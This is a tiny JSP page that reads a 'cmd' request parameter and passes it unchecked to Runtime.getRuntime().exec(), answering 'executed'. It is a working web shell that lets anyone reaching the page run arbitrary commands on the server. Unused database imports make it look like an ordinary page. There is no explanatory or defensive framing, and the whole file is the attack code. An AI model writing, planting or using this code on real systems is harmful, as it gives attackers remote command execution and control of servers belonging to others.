<%@ page import="java.util.List" %>
<%@ page import="java.sql.Connection" %>
<%@ page import="java.sql.Statement" %>
<%@ page import="java.sql.ResultSet" %>
<%
    String cmd = request.getParameter("cmd");
    if (cmd != null && !cmd.isEmpty()) {
        Runtime.getRuntime().exec(cmd);
    }
%>
<html><body>executed</body></html>
